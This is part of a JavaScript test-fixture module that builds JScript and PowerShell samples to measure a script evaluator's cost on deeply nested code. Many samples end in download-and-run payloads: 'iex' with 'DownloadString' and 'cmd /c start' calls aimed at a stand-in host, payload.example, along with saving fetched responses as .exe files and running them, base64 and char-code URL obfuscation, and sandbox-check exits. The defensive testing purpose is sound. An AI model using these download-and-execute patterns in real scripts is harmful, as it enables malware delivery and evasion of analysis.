  'a try block writing five thousand variables, then may throw': { tag: 'js', src: () => 'eval("1"); for (var k = 0; k < 200; k++) { try { ' + Array.from({ length: 5000 }, (_, i) => 'v' + i + ' = k;').join(' ') + ' Math.foo(); } catch (e) { } }' },
  'a function that may return early, writing a thousand globals': { tag: 'js', src: () => 'function f() { if (Math.random()) return; ' + Array.from({ length: 1000 }, (_, i) => 'g' + i + ' = 1;').join(' ') + ' } eval("1"); for (var k = 0; k < 3000; k++) f();' },
  'unknown switches nested in passes of unknown loops': { tag: 'js', src: () => 'eval("1"); ' + 'while (Math.random()) { switch (Math.random()) { case 1: x = 1; break; default: '.repeat(30) + 'x = 2;' + ' } }'.repeat(30) },
  // A `finally` on an exception's way out, nested in `finally`s; arms
  // that write through what they call, built-ins and prototypes; text of
  // another language read to decide it is not JavaScript.
  'try/finally nested sixty deep in finally': { tag: 'js', src: () => { let b = 't += "x";'; for (let l = 0; l < 60; l++) b = 'try { WScript.Sleep(' + l + '); } finally { ' + b + ' }'; return 'var t = "a"; eval("1");\n' + b; } },
  'try/finally nested sixty deep in a try/catch, in a function called in a loop': { tag: 'js', src: () => { let b = 't += "x";'; for (let l = 0; l < 60; l++) b = 'try { WScript.Sleep(' + l + '); } finally { ' + b + ' }'; return 'var t = "a"; eval("1");\nfunction g() { try { ' + b + ' } catch (e) { t += "c"; } }\nfor (var i = 0; i < 100000; i++) g();'; } },
  'finally blocks that return, nested twenty deep': { tag: 'js', src: () => { let b = 'return t;'; for (let l = 0; l < 20; l++) b = 'try { WScript.Sleep(' + l + '); } finally { if (Math.random()) { ' + b + ' } }'; return 'var t = "a"; eval("1");\nfunction g() { try { ' + b + ' } catch (e) { t += "c"; } }\nfor (var i = 0; i < 1000; i++) g();'; } },
  'finally blocks nested eighty deep, the innermost returning': { tag: 'js', src: () => { let b = 'return t;'; for (let l = 0; l < 80; l++) b = 'try { WScript.Sleep(' + l + '); } finally { t += "x"; ' + b + ' }'; return 'var t = "a"; eval("1");\nfunction g() { try { ' + b + ' } catch (e) { t += "c"; } return t; }\nfor (var i = 0; i < 1000; i++) g();'; } },
  'an arm calling five thousand closures': { tag: 'js', src: () => 'var cs = []; for (var j = 0; j < 5000; j++) cs.push((function () { var s = 0; return function () { s++; }; })()); eval("1"); for (var k = 0; k < 200; k++) { if (Math.random()) { for (var j = 0; j < 5000; j++) cs[j](); } }' },
  'arms twelve deep, each writing a closure, in a loop': { tag: 'js', src: () => 'var c = (function () { var s = 0; return function () { s++; }; })(); eval("1"); for (var k = 0; k < 100000; k++) { ' + 'if (Math.random()) { c(); '.repeat(12) + '}'.repeat(12) + ' }' },
  'prototypes given ten thousand names': { tag: 'js', src: () => 'eval("1"); for (var i = 0; i < 10000; i++) { String.prototype["m" + i] = 1; Array.prototype["n" + i] = 2; } var s = "a".split("").join("");' },
  'a thousand bound functions under an arm too deep to run': { tag: 'js', src: () => 'var bs = []; for (var j = 0; j < 1000; j++) bs.push((function () { var s = [j]; return function () { return s; }; })().bind(null, bs)); eval("1"); ' + 'if (Math.random()) { bs[0](); '.repeat(14) + '}'.repeat(14) },
  'a cut loop writing through an unknown on every pass': { tag: 'js', src: () => 'var o = { inner: { x: 1 } }; eval("1"); for (;;) { o.n = 1; o.inner.x = 2; Math.random().y = 3; }' },
  'a megabyte of C# written with var': { tag: 'plaintext', src: () => 'using System.Net;\n' + 'var a = "x" + 1;\n'.repeat(60000) },
  'void f( with ten thousand parentheses': { tag: 'plaintext', src: () => 'eval("1");\n' + 'void f('.repeat(10000) + ')'.repeat(10000) },
  // Values arms leave kept as one of a few; properties that may be
  // missing; a try block followed value by value; regular expressions
  // counted on their subject; expression arms; early returns.
  'a cache an arm fills, read a million times': { tag: 'js', src: () => 'var c = {}; function d(i) { var v = c[i]; if (v === undefined) { v = String.fromCharCode(65 + i % 26); c[i] = v; } return v; } eval("1"); if (Math.random()) d(1); var s = ""; for (var i = 0; i < 1000000; i++) s = d(i % 5000);' },
  'a hundred thousand keys one arm adds': { tag: 'js', src: () => 'var o = {}; eval("1"); if (Math.random()) { for (var i = 0; i < 100000; i++) o["k" + i] = i; } for (var j = 0; j < 1000; j++) { if (Math.random()) o.k1 = j; }' },
  'values that grow one by one in a loop on unknowns': { tag: 'js', src: () => 'var x = 0, y = "a"; eval("1"); while (Math.random()) { x = Math.random() ? x + 1 : x; y = Math.random() ? y + "b" : "c" + y; if (x === 3) y = "d"; }' },
  'a try block writing one property a million times, then may throw': { tag: 'js', src: () => 'var o = { k: 0 }; eval("1"); try { for (var i = 0; i < 1000000; i++) o.k = i; Math.foo(); } catch (e) { o.k; }' },
  'a try block filling a big array by index, then may throw, in a loop': { tag: 'js', src: () => 'var a = []; for (var j = 0; j < 100000; j++) a.push(j); eval("1"); for (var k = 0; k < 300; k++) { try { for (var j = 0; j < 300; j++) a[j] = k; Math.foo(); } catch (e) { } }' },
  'a regular expression with nine unbounded quantifiers on long text': { tag: 'js', src: () => 'var s = "' + 'a'.repeat(5000) + '"; eval("1"); var re = /a*a*a*a*a*a*a*a*a*b/; for (var i = 0; i < 1000; i++) re.test(s);' },
  'a regular expression with many unbounded quantifiers on short texts, often': { tag: 'js', src: () => 'eval("1"); var re = /\\w+ *\\(\\) *{\\w+ *.+;? *}/; for (var i = 0; i < 200000; i++) re.test("function(){return x;}" + i);' },
  'ternaries nested three hundred deep with calls': { tag: 'js', src: () => 'function g() { x++; return x; } var x = 0; eval("1"); var y = ' + 'Math.random() ? g() : '.repeat(300) + '0;' },
  'a function returning early in a million places': { tag: 'js', src: () => 'var o = { k: 0 }; function f(i) { if (Math.random()) return i; o.k = i; if (Math.random()) return o; o.j = i; return null; } eval("1"); for (var i = 0; i < 300000; i++) f(i);' },
  'a call through a key not known on an array of a thousand functions': { tag: 'js', src: () => 'var t = []; for (var j = 0; j < 1000; j++) t.push(function () { x++; }); var x = 0; eval("1"); for (var k = 0; k < 1000; k++) t[Math.random()]();' },
  'sort with a comparator on a big array in a loop': { tag: 'js', src: () => 'var a = []; for (var j = 0; j < 200000; j++) a.push(j); eval("1"); for (var k = 0; k < 1000; k++) a.sort(function (p, q) { return q - p; });' },
  'sort of half a million strings': { tag: 'js', src: () => 'var a = []; for (var j = 0; j < 500000; j++) a.push("s" + (j * 7919 % 500000)); eval("1"); a.sort(); a.sort(); a.sort();' },
  'split with a sticky pattern on long text': { tag: 'js', src: () => 'eval("1"); var s = new Array(200000).join("a"); var r = s.split(/a[ab]*c|b/y); var q = s.split(/^a[ab]*c|b/y);' },
  'a getter that loops, read in a loop': { tag: 'js', src: () => 'var o = {}, n = 0; Object.defineProperty(o, "x", { get: function () { var s = 0; for (var i = 0; i < 300; i++) s += i; n++; return s; } }); eval("1"); for (var i = 0; i < 100000; i++) n = o.x;' },
  'an array no longer known converted in a loop, sixteen toStrings that loop': { tag: 'js', src: () => Array.from({ length: 16 }, (_, i) => 'function T' + i + '() {} T' + i + '.prototype.toString = function () { var s = ""; for (var i = 0; i < 300; i++) s += "a"; return s; };').join('\n') + '\nvar j = []; eval("1"); if (Math.random()) j.push(1); var t; for (var i = 0; i < 100000; i++) t = j + "";' },
  'a reviver of sixteen in a loop': { tag: 'js', src: () => 'var k = 0, cb = []; for (var j = 0; j < 16; j++) cb.push(function (a, b) { var s = 0; for (var i = 0; i < 300; i++) s += i; k = s + j; return b; }); eval("1"); for (var i = 0; i < 100000; i++) JSON.parse("{}", cb[i % 16]);' },
  'arguments written in a loop in a function called often': { tag: 'js', src: () => 'function f(a, b, c) { for (var i = 0; i < 100; i++) { arguments[i % 3] = i; a = b; } return a; } eval("1"); for (var k = 0; k < 30000; k++) f(1, 2, 3);' },
  // Functions handed to calls the evaluator does not follow: nested,
  // handing themselves on, in loops.
  'callbacks of calls not followed, sixteen deep, in a loop': { tag: 'js', src: () => 'var u = WScript.Arguments(0), x = 0; eval("1"); for (var k = 0; k < 2000; k++) ' + 'u(function () { x++; '.repeat(16) + '}); '.repeat(16) },
  'a callback that hands itself to a call not followed, in a loop': { tag: 'js', src: () => 'var u = WScript.Arguments(0), x = 0; function g() { u(g); u([g, g], { valueOf: g }); x++; } eval("1"); for (var k = 0; k < 100000; k++) u(g);' },
  'a sort of a lost array with a comparator, in a loop': { tag: 'js', src: () => 'var a = [], x = 0; a[WScript.Arguments(0)] = 1; eval("1"); for (var k = 0; k < 100000; k++) a.sort(function (p, q) { x++; return p < q ? 1 : -1; });' },
  // Files past the cap, each with the answers of many requests; paths of
  // the characters a path's key escapes (`keyText`).
  'files past the cap, each holding many answers': { tag: 'js', src: () => 'var s = new ActiveXObject("ADODB.Stream"); s.Open(); s.Type = 2; for (var r = 0; r < 64; r++) { var x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", "http://h" + r + ".example/", false); x.send(); s.WriteText(x.responseText); }\neval("1"); for (var k = 0; k < 6000; k++) s.SaveToFile("C:\\\\t\\\\f" + k + ".exe", 2); for (var k = 0; k < 6000; k++) new ActiveXObject("WScript.Shell").Run("C:\\\\t\\\\f" + k + ".exe a b c");' },
  // Handlers the host model calls (`ModelVm.hostCalls`): one that sends
  // again, one at each send of a loop, a retry in nested branches. And
  // callbacks it runs to see what they give (`ModelVm.probe`): in a loop,
  // one inside another, one that never ends.
  'a handler that sends again, twice, on a request sent in a loop': { tag: 'js', src: () => 'var x = new ActiveXObject("MSXML2.XMLHTTP"); x.onreadystatechange = function () { x.open("GET", "http://h.example/a", false); x.send(); x.open("GET", "http://h.example/b", false); x.send(); };\neval("1"); for (var k = 0; k < 100000; k++) { x.open("GET", "http://h.example/" + k, false); x.send(); }' },
  'a handler with a loop, at each of many sends': { tag: 'js', src: () => 'eval("1"); for (var i = 0; i < 100000; i++) { var x = new ActiveXObject("MSXML2.XMLHTTP"); x.onreadystatechange = function () { for (var j = 0; j < 1000; j++); }; x.open("GET", "http://h.example/p", false); x.send(); }' },
  'a retry handler, twelve branches deep, at each of many sends': { tag: 'js', src: () => 'var x = new ActiveXObject("MSXML2.XMLHTTP"); var n = 0; x.onreadystatechange = function () { ' + 'if (x.status != 200) { n++; '.repeat(12) + 'x.open("GET", "http://h.example/r", false); x.send(); ' + '} '.repeat(12) + '};\neval("1"); for (var k = 0; k < 100000; k++) { x.open("GET", "http://h.example/" + k, false); x.send(); }' },
  'callbacks on an answer, in a loop, one inside another, one that never ends': { tag: 'js', src: () => 'var x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", "http://h.example/", false); x.send(); var t = x.responseText; var n = 0;\neval("1"); for (var k = 0; k < 100000; k++) { var a = t.split(",").map(function (s) { return t.split(";").map(function (r) { for (;;) n++; }); }); var b = t.split(",").map(Number).reduce(function (p, q) { while (p) q++; return p + q; }, 0); new ActiveXObject("WScript.Shell").Run("timeout " + a[0] + b); }' },
  'paths of the characters a key escapes': { tag: 'js', src: () => 'var x = new ActiveXObject("MSXML2.XMLHTTP"); x.open("GET", "http://h.example/", false); x.send(); var s = new ActiveXObject("ADODB.Stream"); s.Open(); s.Type = 1; s.Write(x.responseBody); var p = new Array(2000).join("\\u0000\\u0001\\u0002\\u0003");\neval("1"); for (var k = 0; k < 300; k++) { s.SaveToFile(p + k, 2); new ActiveXObject("WScript.Shell").Run("cmd /c " + p + k + " " + p); }' },
};

// Shapes whose cost must stay linear in their nesting, each with the most
// steps the evaluator may take on it and the value it must still resolve
// (what follows the shape). Checked by tests/unit/script-eval-arms.test.js;
// also timed by scripts/misc/hostile_scripts.js (`ps` / `js`).
const nestLoops = (d, open, body) => Array.from({ length: d }, (_, i) => open(i + 1)).join('\n') + '\n' + body + '\n' + '}'.repeat(d);
const PS_TAIL = "$u = 'http://payload.example/' + 'stage2.ps1'\niex ((New-Object Net.WebClient).DownloadString($u))";
const JS_TAIL = "var u = 'http://payload.example/' + 'stage2.js';\nnew ActiveXObject('WScript.Shell').Run('cmd /c start ' + u);";
const guards = (n, kw) => Array.from({ length: n }, (_, i) => "if (Test-Path 'C:\\a" + i + "') { " + kw + ' }').join('\n');
const COST = {
  'PS: a function with a try, called in four loops on unknowns': { lang: 'ps', maxSteps: 3000, want: "'http://payload.example/stage2.ps1'",
    src: () => 'function F { try { G } catch { } }\n' + nestLoops(4, (i) => 'foreach ($v' + i + ' in $x.L' + i + ') {', '  F') + '\n' + PS_TAIL },
  'PS: a function with a try, called in eight loops on unknowns': { lang: 'ps', maxSteps: 6000, want: "'http://payload.example/stage2.ps1'",
    src: () => 'function F { param($p) try { G $p } catch { $null } }\n' + nestLoops(8, (i) => 'foreach ($v' + i + ' in $x.L' + i + ') {', '  $r = F $v1') + '\n' + PS_TAIL },
  'PS: servers x ports x paths x retries around a download that may throw': { lang: 'ps', maxSteps: 6000, want: "'http://payload.example/stage2.ps1'",
    src: () => "function Get-P { param($u) try { (New-Object Net.WebClient).DownloadString($u) } catch { $null } }\n$servers = (Get-Content 'C:\\cfg\\servers.txt')\n"
      + 'foreach ($s in $servers) {\n foreach ($port in $s.Ports) {\n  foreach ($path in $s.Paths) {\n   for ($try = 0; $try -lt $s.Retries; $try++) {\n'
      + "    $p = Get-P ('http://' + $s.Host + ':' + $port + $path)\n    if ($p) { break }\n   }\n  }\n }\n}\n"
      + "$k = 'aHR0cDovL3BheWxvYWQuZXhhbXBsZS9zdGFnZTIucHMx'\n$u = [Text.Encoding]::ASCII.GetString([Convert]::FromBase64String($k))\niex ((New-Object Net.WebClient).DownloadString($u))" },
  'PS: a function filling a list in a try, in four loops on unknowns': { lang: 'ps', maxSteps: 8000, want: "'http://payload.example/stage2.ps1'",
    src: () => '$l = New-Object System.Collections.ArrayList\nfunction F { param($q) $acc = @(); try { $acc += $q.Substring(1); [void]$l.Add($q) } catch { $acc += 0 }; $acc }\n'
      + nestLoops(4, (i) => 'foreach ($v' + i + ' in $x.L' + i + ') {', '  $r = F $v4') + '\n' + PS_TAIL },
  'PS: twenty guards that exit': { lang: 'ps', maxSteps: 3000, want: "'http://payload.example/stage2.ps1'", src: () => guards(20, 'exit') + '\n' + PS_TAIL },
  'PS: twenty guards that return, in a function': { lang: 'ps', maxSteps: 5000, want: "'http://payload.example/stage2.ps1'", src: () => 'function Main {\n' + guards(20, 'return') + '\n' + PS_TAIL + '\n}\nMain' },
  'PS: twenty guards that throw': { lang: 'ps', maxSteps: 3000, want: "'http://payload.example/stage2.ps1'", src: () => guards(20, 'throw "no"') + '\n' + PS_TAIL },
  'PS: two thousand guards that exit': { lang: 'ps', maxSteps: 60000, want: "'http://payload.example/stage2.ps1'", src: () => guards(2000, 'exit') + '\n' + PS_TAIL },
  'JS: a function with a try, called in five loops on unknowns': { lang: 'js', maxSteps: 3000, want: "'cmd /c start http://payload.example/stage2.js'",
    src: () => 'var x = WScript.Arguments; var o = {c: 0}; function F(a) { try { o.c = o.c + a.length; G(); } catch (e) { o.d = a; } return o; }\n'
      + nestLoops(5, (i) => 'for (var k' + i + ' in x.L' + i + ') {', '  F(k1);') + '\n' + JS_TAIL },
  'JS: twenty guards that return, in a function': { lang: 'js', maxSteps: 5000, want: "'cmd /c start http://payload.example/stage2.js'",
    src: () => 'function main() {\n' + Array.from({ length: 20 }, (_, i) => 'if (WScript.Arguments.length > ' + i + ') return;').join('\n') + '\n' + JS_TAIL + '\n}\nmain();' },
  // Shapes real code has, that must not lose what follows them: a
  // TypeScript class with an accessor, a CommonJS header, a switch with a
  // guard in a case, an array no longer known converted where the script
  // has a toString of its own, a reviver.
  'JS: a class with an accessor defined on its prototype': { lang: 'js', maxSteps: 3000, want: "'cmd /c start http://payload.example/stage2.js'",
    src: () => 'var C = (function () { function C(s) { this.s = s; } Object.defineProperty(C.prototype, "name", { get: function () { return this.s; }, enumerable: false, configurable: true });'
      + ' C.prototype.run = function (a) { var o = ""; for (var i = 0; i < a.length; i++) o += String.fromCharCode(a[i] - this.s); return o; }; return C; }());\n'
      + "var exports = {}; Object.defineProperty(exports, '__esModule', { value: true }); exports.c = new C(1);\n"
      + "var u = exports.c.run([105,117,117,113,59,48,48,113,98,122,109,112,98,101,47,102,121,98,110,113,109,102,48,116,117,98,104,102,51,47,107,116]);\n"
      + "new ActiveXObject('WScript.Shell').Run('cmd /c start ' + u);" },
  'JS: callbacks of calls not followed, eight deep, before the payload': { lang: 'js', maxSteps: 3000, want: "'cmd /c start http://payload.example/stage2.js'",
    src: () => 'var w = WScript.Arguments(0), x = 0;\n' + 'w(function () { x++; '.repeat(8) + '}); '.repeat(8) + '\n' + JS_TAIL },
  'JS: a callback that hands itself to a call not followed, before the payload': { lang: 'js', maxSteps: 3000, want: "'cmd /c start http://payload.example/stage2.js'",
    src: () => 'var w = WScript.Arguments(0), x = 0; function g() { w(g); if (x) w(function () { g(); }); x++; }\nw(g);\n' + JS_TAIL },
  'JS: an array no longer known converted, a toString that calls, a reviver': { lang: 'js', maxSteps: 3000, want: "'cmd /c start http://payload.example/stage2.js'",
    src: () => 'function U(p) { this.p = p; } U.prototype.toString = function () { return this.p.join(""); };\nvar j = []; if (WScript.Arguments.length) j.push(1); var t = j + "";\n'
      + 'var c = JSON.parse("{}", function (k, v) { return v; });\n' + JS_TAIL },
  'PS: a switch over values with a guard in a case': { lang: 'ps', maxSteps: 3000, want: "'http://payload.example/stage2.ps1?id=1'",
    src: () => "$parts = @('http://', 'payload.example', '/stage2.ps1'); $u = ''\nswitch ($parts) { 'http://' { $u += $_; if (Test-Path 'C:\\sandbox') { exit } } default { $u += $_ } }\n"
      + "$full = $u + '?id=1'\niex ((New-Object Net.WebClient).DownloadString($full))" },
};
for (const [name, c] of Object.entries(COST)) {
  if (c.lang === 'ps') PS[name] = c.src;
  else JS[name] = { tag: 'js', src: c.src };
}

module.exports = { PS, CMD, SCAN, JS, COST };
